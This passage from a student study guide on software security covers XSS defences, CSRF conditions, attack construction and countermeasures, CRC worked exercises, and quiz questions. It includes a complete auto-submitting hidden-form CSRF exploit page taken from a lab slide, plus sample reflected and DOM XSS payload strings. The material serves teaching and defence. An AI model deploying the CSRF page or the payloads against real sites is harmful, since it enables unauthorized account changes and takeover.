| Slide example | `search?term=<script>…` | Malicious blog comment | `trackSearch` + `document.write` |
| Quick tell | Server **echoes** your input *immediately* | Server **saves, then shows later** | Page's own JS **writes data into the page** |

---

### B1.5 Preventing XSS `[WEB-7]`

🧸 **Imagine this:** A mail-room clerk who (1) puts every letter in a plastic sleeve so nothing inside can act (*encode*), (2) rejects envelopes that look wrong at the door (*filter*), and (3) stamps every parcel with its true contents label so nobody mistakes a book for a bomb (*headers*).

**Three defences (subtypes):**

#### 1) Encode data on output
- 📖 **Bookish:** When outputting data into an HTTP response, convert characters that have special meaning in HTML into their **entity** equivalents so the browser treats them as **text**, not markup.
- ✏️ **Easy:** Turn `<` and `>` into harmless look-alikes so they can't start a tag.
- 🌍 **Example (slide):** `<!DOCTYPE>` becomes `&lt;!DOCTYPE&gt;` (the slide writes it as `&lt!DOCTYPE&gt!`). An attacker's `<script>` shows up on screen as **text** instead of running.

#### 2) Filter input on arrival
- 📖 **Bookish:** Validate user-supplied data when it is received, accepting only data that matches what is expected.
- ✏️ **Easy:** Check at the door: is this what I expected?
- 🌍 **Examples (slide) — three sub-checks:**
  - *URL expected* → check it **starts with a safe protocol** such as **HTTP/HTTPS**; reject `javascript:` or `data:`.
  - *Numeric expected* → check it **really contains an integer**.
  - *Free-ish text* → check it contains **only an expected set of characters**.

#### 3) Use appropriate response headers
- 📖 **Bookish:** For responses not intended to contain HTML/JavaScript, set **`Content-Type`** and **`X-Content-Type-Options`** so browsers interpret the response **as intended**.
- ✏️ **Easy:** Label the response properly so the browser doesn't "helpfully" treat data as a web page.
- 🌍 **Example:** A JSON API sends `Content-Type: application/json` and `X-Content-Type-Options: nosniff` *(📎 the nosniff value is beyond the slides)* so the browser won't run it as HTML.

**Which defence for which problem?** Output problem → *encode*. Bad data arriving → *filter*. Wrong type of content being interpreted as page → *headers*. **Best practice is to use them together.** *(📎)*

---

## B2. CSRF — Cross-Site Request Forgery `[WEB-8]`

🧸 **Imagine this:** You're logged in at your bank. Meanwhile a stranger's flyer says "Free coffee, sign here!" — and the form under your pen is **secretly the bank's "change my email" form**. You didn't mean to, but your signature (your **cookie**) is on it, so the bank accepts it.

📖 **Bookish:** A vulnerability that **allows an attacker to induce users to perform actions that they do not intend to perform.**

✏️ **Easy:** A bad website makes **your browser** send a request to a good website where you're logged in — and the good site thinks *you* asked.

🌍 **Example (slide story):** You click a link in a Facebook post about "how Tom Cruise stays young". A strange page ("Hello darkness my good old friend…") appears; you close it. Hours later your Facebook login says your email/password are wrong — **your account email was changed** by the hidden request.

### B2.1 The three required conditions `[WEB-8]` ⭐ `[SLIDE-FLAGGED]`
All three must be true for CSRF to work.

| Condition | 📖 Bookish | ✏️ Easy | 🌍 Example (and what breaks the attack) |
|---|---|---|---|
| **1. A relevant action** | An action in the app the attacker has reason to induce | Something worth forcing | "Change email address", "transfer money". *If no valuable action exists → nothing to attack.* |
| **2. Cookie-based session handling** | The app identifies the user **only via a session cookie**, which browsers **attach automatically** to requests to that site | The browser auto-signs every request | The `Cookie: session=…` header on `POST /my-account/change-email`. *If requests also needed something the attacker can't supply → fails.* |
| **3. No unpredictable request parameters** | The attacker can **determine/guess all parameter values** | Nothing in the request is a secret | Only `email=…` is needed. *If the request also needs the **current password** or a **CSRF token** → attacker can't forge it.* |

---

### B2.2 How the attack is built — 3 steps `[WEB-9, WEB-10, WEB-11, WEB-12]`

> In the slides "**FB**" is just the lab site **web-security-academy.net**, standing in for Facebook.

#### Step 1 — Learn the request `[WEB-9]`
- 📖 The attacker, using his **own account**, performs the action (change email) while a proxy (**Burp**) **captures** the request/response, to learn the **endpoint and parameters**.
- ✏️ Practise on yourself to learn what the request looks like.
- 🌍 He sees: `POST /my-account/change-email` with body `email=test@test.cu` and his own `Cookie: session=…`.

![Slide 9 — Constructing a CSRF attack, step 1: capture with Burp](images/WEB_slide09.png)
*Caption: [WEB-9] Attacker → Burp proxy → FB server and back; the captured `POST /my-account/change-email` request is shown on the right.*

#### Step 2 — Build the exploit page `[WEB-10]`
- 📖 The attacker creates an **HTML page** containing a **hidden form** that auto-submits a forged request, and hosts it on an **exploit server**.
- ✏️ A trap page that fills in and sends the form by itself.
- 🌍 The slide's page:
```html
<html><body>
  <h1>Hello Darkness My Good Old Friend!!!</h1>
  <iframe style="display:none" name="csrf-iframe"></iframe>
  <form action="https://…web-security-academy.net/my-account/change-email"
        method="POST" target="csrf-iframe" id="csrf-form">
     <input type="hidden" name="email" value="test1716@test.cu">
  </form>
  <script>document.getElementById("csrf-form").submit()</script>
</body></html>
```
- **Why each piece exists:** hidden `<input>` = the forged parameter; **`<iframe display:none>` + `target="csrf-iframe"`** = the form's response loads **invisibly**, so the victim sees only the harmless "Hello Darkness" page; **`<script>…submit()</script>`** = sends automatically, **no click needed**.

![Slide 10 — CSRF step 2: the exploit HTML and how it is served](images/WEB_slide10.png)
*Caption: [WEB-10] Left: exploit HTML. Right: Burp view of storing the page on the exploit server.*

#### Step 3 — Deliver and trigger `[WEB-11]`
- 📖 The attacker **places a link** to the exploit page where the victim will see it; when the victim opens it, the browser **automatically submits** the forged request.
- ✏️ Bait the victim into visiting the trap page.
- 🌍 Link posted in a **blog comment or sent in a message** (slide FAQ) — no change to the site's own HTML needed.

![Slide 11 — CSRF step 3: victim visits the exploit URL](images/WEB_slide11.png)
*Caption: [WEB-11] Victim clicks `url/exploit` → exploit server returns the HTML → victim's browser sends `REQ [cng email]` to the FB server with the victim's cookie → FB responds with the changed email.*

![Slide 12 — Full CSRF illustration](images/WEB_slide12.png)
*Caption: [WEB-12] Complete flow. Top: attacker learns the request via Burp. Bottom: attacker serves the exploit page; the victim fetches it, and the victim's browser then sends the change-email request to the FB server.*

**The whole attack as a story (read the diagram in this order):**
1. Attacker → Burp → FB server: learns the change-email request (top-left).
2. Attacker → Exploit server: uploads the trap page (bottom-left).
3. Victim clicks `url/exploit` → **GET** to exploit server (bottom-right).
4. Exploit server → victim: returns the trap HTML ("Hello darkness…").
5. Victim's browser renders it and **auto-POSTs** `change-email` to the FB server **carrying the victim's cookie**.
6. FB server changes the victim's email → **account takeover is now possible** *(📎 typically via "forgot password" sent to the attacker's new email; the slide just says login credentials no longer work).*

---

### B2.3 The slide's FAQ `[WEB-13]` ⭐ `[SLIDE-FLAGGED]` (very likely scenario fodder)

**Q1. Why didn't the attacker change the email in Step 1, since he already had the POST request?**
→ Because that request carries **the attacker's own cookie**, so it would change **his own** email, not the victim's. FB uses cookies to separate users' sessions.

**Q2. To change the victim's email you need the victim's cookie. How did the exploit page get it?**
→ **It didn't.** The victim clicks the link → sends a **GET** to the exploit server → gets the exploit page → the **victim's browser** is made to send the **POST** to FB, and the browser **automatically attaches the victim's cookie**. The attacker's page never sees the cookie; it just **forces FB** (who already trusts the victim's cookie) to change the email.

**Q3. How can the attacker include the exploit link without changing FB's HTML?**
→ By **sending the link in a message** or **posting it as a comment**.

---

### B2.4 Common defences against CSRF `[WEB-14]`

🧸 **Imagine this:** To prevent forged signatures, the bank (1) puts a **secret serial number** on each form, (2) refuses forms **delivered by strangers' couriers**, (3) checks the form came from **the bank's own office**.

| Defence | 📖 Bookish | ✏️ Easy | 🌍 Example |
|---|---|---|---|
| **CSRF tokens** | A unique, secret, **unpredictable** value generated by the server and included in sensitive requests; the server rejects requests without a valid token | A secret code the attacker can't guess goes with every important request | Hidden `csrf-token=CIwNZNlR…` field in the change-email form. The attacker's trap page can't know it → forged request rejected. (Removes condition 3.) |
| **SameSite cookies** | A cookie attribute that determines **whether one website's cookie is used on requests started by another website** | The browser refuses to attach your cookie when the request comes from another site | Cookie isn't sent when the exploit page auto-submits the form to FB → FB doesn't see you as logged in. (Attacks condition 2.) |
| **Referer-based validation** | The server checks the HTTP request's **Referer** header to confirm the request **originates from its own website** | "Did this really come from my own pages?" | Change-email request coming from `exploit-server.net` is rejected; one coming from `/my-account` is accepted |

> The slide notes these defences **can be bypassed** but bypass techniques are **not in the syllabus** — don't spend time on them.

---

## B3. XSS vs CSRF & "Preventing XSS using CSRF tokens" `[WEB-15]`

### B3.1 XSS vs CSRF — "two-way" vs "one-way" ⭐ `[SLIDE-FLAGGED]`

🧸 **Imagine this:** CSRF is like **tricking someone into mailing a letter** — you can make them *send* it but you never see the reply. XSS is like **having a spy sitting inside their house** — you can send letters, read every reply, and report back.

| | **CSRF** | **XSS** |
|---|---|---|
| 📖 Bookish (slide) | **"One-way"** — attacker can induce the victim to issue an HTTP request but **cannot retrieve the response** | **"Two-way"** — injected script can issue arbitrary requests, **read the responses, and exfiltrate data** to an external domain of the attacker's choice |
| ✏️ Easy | Can **make you do** things | Can **do things and see everything** |
| 🌍 Example | Force an email change; can't read your inbox | Read your session data and send it to the attacker |
| Needs a cookie-based session? | **Yes** (condition 2) | No — script runs *inside* the page |
| Fixes | Tokens, SameSite, Referer | Encode, filter, headers |

> 📎 *Beyond the slides (important consequence):* because XSS is two-way, XSS can **read a page's CSRF token** and then forge a valid request. So **an XSS hole defeats CSRF-token protection.**

### B3.2 Preventing (reflected) XSS using a CSRF token `[WEB-15]`

📖 **Bookish:** A CSRF token added to a URL can prevent a **reflected** XSS attack: the attacker's crafted link must include a valid token, which is **unpredictable** to the attacker.
✏️ **Easy:** Make the link need a secret code the attacker can't guess; then their ready-made poisoned link doesn't work.
🌍 **Example (slide):**
- Vulnerable: `https://insecure-website.com/status?message=<script>/*+Bad+stuff+here...+*/</script>`
- Protected: `https://insecure-website.com/status?csrf-token=CIwNZNlR4XbisJF39I8yWnWX9wX4WFoz&message=<script>…</script>`

**Why it works:** reflected XSS relies on the attacker building a **ready-made URL** and getting the victim to open it. If the site requires a valid, per-user token in that URL, the attacker can't build one that works for the victim.
**Limits** *(📎 beyond slides)*: this idea targets **reflected** XSS (the slide's claim); it doesn't fix stored XSS, where the payload is already inside the site's pages.

---

## B4. Putting it together — attack goals mapped to Part A principles
| Attack | Principle mainly damaged | How |
|---|---|---|
| Reflected/Stored/DOM XSS stealing credentials | **Confidentiality** | Victim's secrets sent to attacker's server |
| XSS performing actions as the victim | **Integrity** | Data changed through the victim's session |
| CSRF changing email | **Integrity** (then Confidentiality via takeover) | Unauthorized state change |
| Account takeover then "I didn't do that" | **Non-repudiation** | Logs show the *victim's* session did it → need extra evidence |

*(📎 This mapping is my study aid, not a slide table.)*

---

# PART C — MATH PROBLEM BANK: CRC (the only formula-like content in the slides)

**Reality check:** neither deck contains a numeric formula. The one calculational procedure is **CRC generation by binary (modulo-2) division** on **[SS-14]**, so this bank drills exactly that. Every answer below was **verified by running code**, not by hand.

### The "formula" (procedure) in one box
```
Given: DATA bits, DIVISOR (generator) with k bits
1. Append (k − 1) zeros to DATA                       → "padded data"
2. Divide padded data by DIVISOR using XOR (no borrow, no carry):
      at each position: if leading bit = 1 → XOR the window with the divisor
                        if leading bit = 0 → skip (XOR with 0000…)
3. The last (k − 1) bits left = REMAINDER = CRC
4. TRANSMIT = DATA + CRC  (equivalently, padded data with zeros replaced by CRC)
5. RECEIVER divides the received bits by the same divisor:
      remainder = 000 → accept (no error detected);  remainder ≠ 0 → reject (error detected)
```
**XOR table:** `0⊕0=0, 1⊕1=0, 0⊕1=1, 1⊕0=1`.

---

### Problem 1 — Straightforward plug-in (the slide's own example)
**Q:** Find the CRC for data **100100** with divisor **1101**.

**Working:**
1. Divisor 1101 has k = 4 bits → append **3 zeros**: padded = `100100000`.
2. Bit 1: window `1001` ⊕ `1101` = `0100` → row `010000000`
3. Bit 2: window `1000` ⊕ `1101` = `0101` → row `001010000`
4. Bit 3: window `1010` ⊕ `1101` = `0111` → row `000111000`
5. Bit 4: window `1110` ⊕ `1101` = `0011` → row `000001100`
6. Bit 5: leading bit is 0 → skip.
7. Bit 6: window `1100` ⊕ `1101` = `0001` → row `000000001`
8. Quotient bits (1 where we XORed, 0 where we skipped): `111101` ✔ matches [SS-14].
9. Remainder = last 3 bits = `001` ✔ matches the highlighted box on the slide.

**Final answer: CRC = `001`; transmitted frame = `100100001`.**

---

### Problem 2 — Plug-in with different numbers
**Q:** Data **1101011**, divisor **1011**. Find the CRC and the transmitted frame.

**Working:**
1. k = 4 → append 3 zeros: `1101011000`.
2. Bit 1: `1101` ⊕ `1011` = `0110` → `0110011000`
3. Bit 2: `1100` ⊕ `1011` = `0111` → `0011111000`
4. Bit 3: `1111` ⊕ `1011` = `0100` → `0001001000`
5. Bit 4: `1001` ⊕ `1011` = `0010` → `0000010000`
6. Bit 5: leading 0 → skip.
7. Bit 6: `1000` ⊕ `1011` = `0011` → `0000000110`
8. Bit 7: leading 0 → skip.
9. Last 3 bits: `110`.

**Final answer: CRC = `110`; frame = `1101011110`.**

---

### Problem 3 — Receiver check (accept case)
**Q:** A receiver gets **1101011110** and uses divisor **1011**. Is it accepted?

**Working:**
1. Divide the *whole received frame* (no extra zeros).
2. Bit 1: `1101`⊕`1011`=`0110` → `0110011110`
3. Bit 2: `1100`⊕`1011`=`0111` → `0011111110`
4. Bit 3: `1111`⊕`1011`=`0100` → `0001001110`
5. Bit 4: `1001`⊕`1011`=`0010` → `0000010110`
6. Bit 5: skip.
7. Bit 6: `1011`⊕`1011`=`0000` → `0000000000`
8. Bit 7: skip. Remainder = last 3 bits = `000`.

**Final answer: Remainder `000` → ACCEPT (no error detected).**

---

### Problem 4 — Word problem: a bit flips in transit (reject case)
**Q:** A student-result system (slide 14's CGPA scenario) sends the frame from Problem 1 (`100100001`, divisor `1101`). Noise flips the **2nd bit**, so the receiver gets **110100001**. What happens, and which security principle is involved?

**Working:**
1. Received = `110100001`. Divide by `1101`.
2. Bit 1: window `1101` ⊕ `1101` = `0000` → row `000000001`
3. Bits 2–6: all leading bits 0 → skip.
4. Remainder = last 3 bits = `001` (non-zero).
5. Non-zero remainder means the data changed → **reject / request resend**.
6. Detecting unauthorised or accidental alteration = **Integrity**.

**Final answer: Remainder `001` ≠ 0 → frame REJECTED; principle: INTEGRITY.**

---

### Problem 5 — Find-the-unknown
**Q (a):** A CRC uses the 5-bit divisor `10011`. How many zeros are appended, and how long is the transmitted frame for 8 data bits?
**Q (b):** Data **101101**, divisor **1101** — what is transmitted?

**Working (a):**
1. Zeros appended = k − 1 = 5 − 1 = **4**.
2. Frame length = data bits + CRC bits = 8 + 4 = **12**.

**Working (b):**
1. k = 4 → append 3 zeros: `101101000`.
2. Bit 1: `1011`⊕`1101`=`0110` → `011001000`
3. Bit 2: `1100`⊕`1101`=`0001` → `000011000`
4. Bits 3–4: leading 0 → skip.
5. Bit 5: `1100`⊕`1101`=`0001` → `000000010`
6. Bit 6: skip. Remainder = `010`.
7. Check: dividing `101101010` by `1101` gives remainder `000` ✔.

**Final answers: (a) 4 zeros; 12-bit frame. (b) CRC = `010`; frame = `101101010`.**

---

### Problem 6 — Comparison / conceptual: why CRC alone does not stop an attacker
**Q:** A results clerk stores CGPA record bits **110101** with divisor **1001**. (a) Compute the frame. (b) A malicious insider changes the data to **110111** and **recomputes the CRC**. Will the receiver detect the forgery? (c) What should be used instead?

**Working (a):**
1. k = 4 → append 3 zeros: `110101000`.
2. Bit 1: `1101`⊕`1001`=`0100` → `010001000`
3. Bit 2: `1000`⊕`1001`=`0001` → `000011000`
4. Bits 3–4: skip.
5. Bit 5: `1100`⊕`1001`=`0101` → `000001010`
6. Bit 6: `1010`⊕`1001`=`0011` → `000000011`
7. CRC = `011`; frame = `110101011`.

**Working (b):**
1. New data `110111` → padded `110111000`.
2. Bit 1: `1101`⊕`1001`=`0100` → `010011000`
3. Bit 2: `1001`⊕`1001`=`0000` → `000001000`
4. Bits 3–5: skip.
5. Bit 6: `1000`⊕`1001`=`0001` → `000000001`
6. New CRC = `001` → forged frame `110111001`.
7. Receiver divides `110111001` by `1001`: bit 1 → `010011001`; bit 2 → `000001001`; bit 6: `1001`⊕`1001`=`0000` → remainder `000` → **accepted**.

**Working (c):** CRC has **no secret** — anyone can recompute it. Use a **hash/MAC** *(📎 beyond slides: a keyed hash)* or, per the slides, **digital signatures and logs** so tampering is detected and attributable (**non-repudiation**).

**Final answers: (a) frame `110101011`. (b) Forged frame `110111001` passes the check — NOT detected. (c) Use cryptographic hash/signature plus logs; CRC only catches *accidental* errors.**

---

### Problem 7 (bonus) — Reading numbers off the slides
**Q:** [SS-4] says the Bangladesh Bank attackers attempted $1B and got away with $101M. What percentage was **not** stolen? Also, by [SS-10], what percentage of developers do **not** ship code with known vulnerabilities?

**Working:**
1. Stolen fraction = 101M ÷ 1000M = 0.101 = **10.1%**.
2. Not stolen = 100% − 10.1% = **89.9%**.
3. Shipped with known vulnerabilities = 67% → did **not** = 100% − 67% = **33%**.

**Final answers: 89.9% of the attempted amount was not stolen; 33% of developers did not ship known-vulnerable code.**

---

# PART D — GAP-CLOSER: THE CONFUSIONS THAT QUIZZES LOVE

### D1. Concepts that sound alike
| Pair | Difference in one line | Mini-example |
|---|---|---|
| Software security vs security software | Building *safe code* vs installing *protective tools* | Input validation vs firewall |
| Software security vs application security | **Proactive (build-in)** vs **reactive (after deployment)** | Secure design vs patching in production |
| Reliability vs security | Right people *can* vs wrong people *can't* | "Bob can read" vs "Government can't read" |
| Defect vs vulnerability | A bug vs a bug an attacker can exploit | Typo in label vs unchecked input |
| Threat vs vulnerability | Danger from outside vs weakness inside | Hacker group vs unpatched server |
| Attack path vs attack surface | One route vs all routes | One URL parameter vs every entry point |
| Risk vs uncertainty | Quantifiable probability vs not quantifiable | "1% chance" vs "no idea" |
| Privacy vs confidentiality vs secrecy | *My* data/*my* control · *your* data/*my* duty · the *mechanism* | Patient · doctor · encryption |
| Integrity vs authenticity | Data not altered vs talking to the right party | Unchanged file from impostor = integrity OK, authenticity broken |
| Integrity vs non-repudiation | Data wasn't changed vs you can't deny doing it | Hash vs signature/log |
| Policy vs profile vs target | Enterprise vs device type vs exact product | Bank vs firewalls vs XYZ firewall |
| DoS vs DDoS | One source vs many zombies | One PC vs botnet |
| Ransomware: which principle? | **Availability** (data inaccessible) | Encrypted hospital files |

### D2. XSS vs CSRF decision shortcuts
| Clue in the scenario | Answer |
|---|---|
| Attacker needs to **read** data/responses | **XSS** (two-way) |
| Attacker only forces a **state change** while victim is logged in | **CSRF** (one-way) |
| Payload in URL, echoed right back | **Reflected XSS** |
| Payload saved and shown to all later visitors | **Stored XSS** |
| Server never sees the payload; page's own JS writes URL data into the page | **DOM XSS** |
| Hidden auto-submitting form on another site | **CSRF** |
| Request needs current password / unpredictable token and attack fails | A CSRF **condition (3)** is missing |
| Attack works only while victim is logged in because of cookies | CSRF **condition (2)** |

### D3. "Which defence?" cheat table
| Problem                                        | Defence                                         |
| ---------------------------------------------- | ----------------------------------------------- |
| `<script>` showing up as running code          | **Encode output**                               |
| Expected number but got text                   | **Filter input** (integer check)                |
| Expected URL but got `javascript:`             | **Filter input** (allow http/https only)        |
| JSON/plain response being run as HTML          | **Content-Type + X-Content-Type-Options**       |
| Forged state-changing request                  | **CSRF token**                                  |
| Request from another site carrying your cookie | **SameSite cookie**                             |
| Check where the request came from              | **Referer validation**                          |
| Sending cipher text is intercepted             | **Confidentiality holds** (can't understand it) |
| Server crash → no service                      | **Redundancy** (availability)                   |
| "I never did that"                             | **Logs / digital signature** (non-repudiation)  |

---

# PART E — Q&A PRACTICE SESSION (38 questions)

**How to use:** cover the answer, commit to a response, then check. Format mix matches your quiz: ✍️ short (3–4 lines), 🔘 MCQ, 🧩 scenario. Scenario questions are weighted heavily on purpose.

**Topic map:** Q1–Q16 foundations · Q17–Q25 CIA+NR · Q26–Q38 web (XSS/CSRF).

---

## Foundations

**Q1 🧩 (Software security vs security software).** A company installs a firewall and an intrusion-detection system and announces "we've done software security." Their web app still contains unchecked input fields. Evaluate the claim.
**Answer:** The claim is wrong. Firewalls and intrusion detection are **security software**, which protects the *environment* the software runs in [SS-2]. **Software security** means engineering the software itself so it continues to function under attack — recognize, resist, tolerate, recover. Unchecked input fields are defects inside the software that a firewall may not stop (e.g., an XSS payload looks like normal web traffic). The firewall is useful, but doesn't replace secure code.

**Q2 🔘 (Software vs application security).** A team discovers an exploit in their live app and releases a hotfix. Which approach is this mainly, and what is its nature?
A) Software security – proactive  B) Software security – reactive  C) Application security – proactive  D) Application security – reactive
**Answer: D.** Defending *after development and deployment* is **application security**, a **reactive** approach [SS-5]. The proactive alternative is to build the input check in from the start.

**Q3 🧩 (Why software security / patch timeline).** Company X learned of a library vulnerability and its vendor patch in January but didn't install it until June. Attackers used the flaw in March. Which slide statements and which part of the intrusion graph does this match?
**Answer:** It matches "most successful attacks result from exploiting **known, unpatched** software vulnerabilities" [SS-3]. On the graph [SS-11], March sits **after disclosure and after the patch release** — the high-intrusion region where a patch exists but isn't applied. The fix is faster patch management; the lesson is that patch *release* ≠ patch *installed*.

**Q4 🔘 (Dependability).** Which statement is a **security** statement rather than a **reliability** statement?
A) "Teachers will be able to open the results file."  B) "Students will not be able to edit the results file."  C) "The portal will be up at 9 a.m."  D) "Alice will be able to log in."
**Answer: B.** Security says who *cannot* do something; reliability says who *can* (A, C, D) [SS-6]. Dependability = reliability + security.

**Q5 🧩 (Terminology mapping).** An online shop has a customer database, a login page, a search box, a public API, and an admin panel. Hackers target shops like this. The search box does not validate input, and that can be turned into a script. Map: asset, attack paths, attack surface, threat, defect, vulnerability.
**Answer:**
- **Asset:** customer database (and payment data).
- **Attack paths:** via the login page, via the search box, via the API, via the admin panel (each one is a route).
- **Attack surface:** the **sum** of all those paths.
- **Threat:** hackers who target shops (potential danger).
- **Defect:** missing input validation in the search box.
- **Vulnerability:** that defect, since it's reachable and exploitable to compromise the system.

**Q6 🔘 (Attack surface).** The shop adds three new public API endpoints. What happens to the attack surface?
A) Shrinks  B) Unchanged  C) Grows  D) Becomes a threat
**Answer: C.** The attack surface is the sum of all possible attack paths [SS-7]; three new reachable endpoints add paths, so it grows (each endpoint must be secured).

**Q7 ✍️ (Defect vs vulnerability).** Can a defect exist without being a vulnerability? Give an example.
**Answer:** Yes. A defect is any error causing unexpected behaviour; it becomes a **vulnerability** only when an attacker can exploit it to compromise the system [SS-7]. Example: a misaligned button label is a defect, not a vulnerability; an unchecked input that can run scripts is both.

**Q8 🧩 (Privacy / confidentiality / secrecy).** Rina tells her doctor about her illness. The hospital encrypts the records. A nurse tells a neighbour about it. Name which concept each element is, and which one failed.
**Answer:** Rina deciding to share only with her doctor = **privacy** (control of your own secrets). Doctor's duty not to reveal it = **confidentiality** (obligation to protect someone else's secrets) [SS-8]. Encrypting the records = **secrecy** (technical mechanism limiting who can access). The nurse telling the neighbour **breaks confidentiality**.

**Q9 🔘 (Integrity definition).** An authorised administrator legitimately updates a student's name spelling in the database. Is integrity lost?
A) Yes, the data changed  B) No, integrity means no changes since the last **authorised** modification  C) Yes, because admins shouldn't edit  D) Only if backed up
**Answer: B.** Integrity = not altered since the last **authorised** modification [SS-8]. Authorised changes preserve integrity; unauthorised ones (like the CGPA change on [SS-14]) destroy it.

**Q10 🧩 (Integrity vs authenticity).** Bob receives a file whose hash matches the published hash exactly, but the email came from an impostor posing as Alice. Which properties hold?
**Answer:** **Integrity** holds (the file wasn't altered en route — hash matches). **Authenticity** fails — Bob isn't speaking to the right principal [SS-8]. Fix: have Alice **sign** it (digital signature) so both integrity and origin can be verified.

**Q11 🧩 (Hazard, risk, uncertainty).** A hospital's radiation machine has a dose-calculation module. Engineers estimate a 1-in-50,000 chance of a wrong dose per treatment. A brand-new network feature has unknown failure behaviour. Label hazard, critical component, risk, uncertainty.
**Answer:** **Hazard** = the system conditions where a failure can lead to an accident (a miscalculated dose). **Critical component** = the dose module (its failure leads to an accident). **Risk** = the *quantified* probability, 1 in 50,000. **Uncertainty** = the new feature, where risk **cannot be quantified** yet [SS-9].

**Q12 🔘 (Policy ladder).** "Security policy for the XYZ firewall device, running to hundreds of pages." Which level is this?
A) Security policy  B) Protection profile  C) Security target  D) Security principle
**Answer: C.** Security **target** = detailed statement applied to a *particular system*, possibly hundreds of pages [SS-9]. (Policy < 1 page; profile = dozens of pages for a device *type*.)

**Q13 🧩 (Classify statements).** For a university results portal, classify each as policy, profile, or target: (i) "Student grades must be kept confidential." (ii) "All servers storing grades encrypt data at rest." (iii) "The grade DB on server `res-01` uses AES-256."
**Answer:** (i) **Policy** — concise goal. (ii) **Protection profile** — detailed rules for a class of systems (servers). (iii) **Security target** — a specific system with a specific algorithm. Notice specificity increases at each step [SS-9, SS-18].

**Q14 🧩 (Security dilemma).** A team of 10 developers ships a feature with a known XSS bug "because the deadline is Friday." Which parts of the dilemma explain this, and what do the statistics say?
**Answer:** Security isn't developers' primary focus; it's seen as an impediment to functionality [SS-10]. The stats: **86%** don't treat app security as top priority, **29%** think vulnerability-free code must be prioritised, **67%** have shipped code with known vulnerabilities. The consequence follows the intrusion curve on [SS-11]: once discovered and disclosed, intrusions rise.

**Q15 ✍️ (Graph reading).** On the discovery–disclosure–patch graph, why do intrusions keep rising after the patch is released?
**Answer:** After disclosure many attackers know the flaw. A patch existing doesn't mean it's installed; many systems stay unpatched for a while, so attackers still succeed. Only as systems get patched do intrusions decline [SS-11]. *(The explanation is the standard reading; the slide only shows the curve.)*

**Q16 🔘 (Usability spectrum).** Using the slide's spectrum, where does a person using a password manager with unique passwords and a master passphrase sit?
A) Convenient, least secure  B) Typical user position  C) The recommended middle-to-secure zone ("you want to be here")  D) Military level
**Answer: C** [SS-10]. It balances usability and security: unique passwords per site plus one strong passphrase such as the slide's `PurpleMonkeyDishwasherFlyingSaucer7`.

---

## CIA + Non-repudiation

**Q17 🧩 (Slide question: interception).** Eve knows an encrypted confidential message is being sent and intercepts it, hoping to read it. She can't decrypt it. Was confidentiality violated?
**Answer:** **No.** Confidentiality means unauthorised entities **cannot understand or use** the data [SS-13]. Intercepting ciphertext without being able to decrypt it isn't a breach; *knowing a secret exists* isn't a breach either. (If she *could* decrypt it, it would be.)

**Q18 🧩 (Multi-principle scenario).** A staff member changes a student's CGPA without authorisation and later says "not me." (a) Which principle is violated first? (b) Which principle would let you prove who did it? (c) Which techniques apply?
**Answer:** (a) **Integrity** — unauthorised alteration [SS-14]. (b) **Non-repudiation** — which supplements integrity by proving later who did it [SS-16]. (c) Prevent/detect: **CRC/hash** (integrity); prove: **logs** and **digital signatures**.

**Q19 🔘 (Ransomware).** Ransomware encrypts a hospital's patient database and demands payment. Which principle is directly lost per the slides?
A) Confidentiality  B) Integrity  C) Availability  D) Non-repudiation
**Answer: C.** Ransomware encrypting system data makes resources **inaccessible** [SS-15]. *(Nuance 📎: if the attacker also steals a copy, confidentiality is lost too — but the slide classes ransomware under availability.)*

**Q20 🧩 (DDoS).** On salary day a bank's app goes down because thousands of hijacked devices flood it with requests. (a) Identify the attack. (b) Name each role in the slide's diagram. (c) Which technique mitigates availability loss, and how?
**Answer:** (a) **DDoS** — a **distributed** DoS (many machines). (b) **Attacker** → **handlers** → **zombies** (hijacked devices) → **victim** (the bank). (c) **Redundancy** — multiple servers hold the same data/service so others keep serving if some are overwhelmed [SS-15].

**Q21 ✍️ (CRC process).** Explain in 3–4 lines how CRC detects a change in data.
**Answer:** The sender appends (divisor bits − 1) zeros to the data, divides by the divisor using XOR, and attaches the **remainder** to the data. The receiver divides the received bits by the same divisor. A remainder of **0** means no error detected; any non-zero remainder means the data changed [SS-14]. (Worked example: Part C, Problem 1.)

**Q22 🧩 (CRC vs deliberate attacker).** A system uses CRC alone to protect CGPA records from tampering. An insider edits a grade and recalculates the CRC. Will it be caught? What should be added?
**Answer:** **No** — CRC has no secret, so anyone can recompute it (see Part C Problem 6, where the forged frame passes with remainder `000`). Integrity against *deliberate* tampering needs cryptographic **hash/signature** plus **logs** for non-repudiation. *(📎 The CRC-limitation point goes beyond the slides.)*

**Q23 🧩 (Stolen private key).** Alice signs messages with her private key; Bob verifies with her public key. An intruder steals her private key (it was saved in a text file). What breaks and why does the slide warn about it?
**Answer:** The intruder can sign messages that verify as Alice's; Bob can't tell the difference; and Alice can later claim "it was my stolen key" — **non-repudiation collapses** [SS-16]. That's why credentials/private keys shouldn't be stored in plain text files.

**Q24 🔘 (Technique matching).** Which pair correctly matches principle → technique on the slides?
A) Confidentiality → Redundancy  B) Integrity → Logs  C) Availability → Encryption  D) Non-repudiation → Digital signature
**Answer: D.** Confidentiality → encryption; Integrity → CRC/hash; Availability → redundancy; Non-repudiation → logs/digital signature [SS-13…16].

**Q25 🧩 (Mapping a service).** For a mobile banking app, give one control for each of C, I, A, NR and say which principle it serves.
**Answer:** **C:** encrypt user IDs/passwords (e.g., RSA, as in [SS-18]). **I:** verify that the transferred amount matches what the user sent (the slide's integrity policy). **A:** run multiple redundant servers so the app stays up. **NR:** keep transaction logs / digital signatures so a user or staff can't deny a transfer.

---

## Web: XSS & CSRF

**Q26 🔘 (Classify the XSS).** `https://shop.com/search?term=<script>…</script>` returns a page that prints the term directly into the HTML. Nothing is stored. Which type?
A) Stored  B) Reflected  C) DOM-based  D) CSRF
**Answer: B.** The script comes from the **current HTTP request** and is included in the **immediate response** [WEB-2, WEB-3].

**Q27 🧩 (Stored XSS).** A blog's comment box saves any text. An attacker posts a comment containing a `<script>` that prompts for a password. (a) Which type is this? (b) Who is affected? (c) Why is it usually worse than reflected XSS?
**Answer:** (a) **Stored XSS** — the script comes from the database and is shown in later responses [WEB-5]. (b) **Every user who views that blog post.** (c) No crafted link or victim action beyond *visiting the page* is needed, and the payload persists, so the reach is wider.

**Q28 🧩 (DOM-based).** The server's logs show nothing unusual — it never receives the malicious string in the body — yet users running `?search=" onload="alert()` are attacked. The page has JavaScript that reads the search value from the URL and calls `document.write`. (a) Which XSS type? (b) Explain how `onload` ends up in the page. (c) Why can't server-side output encoding alone fix this?
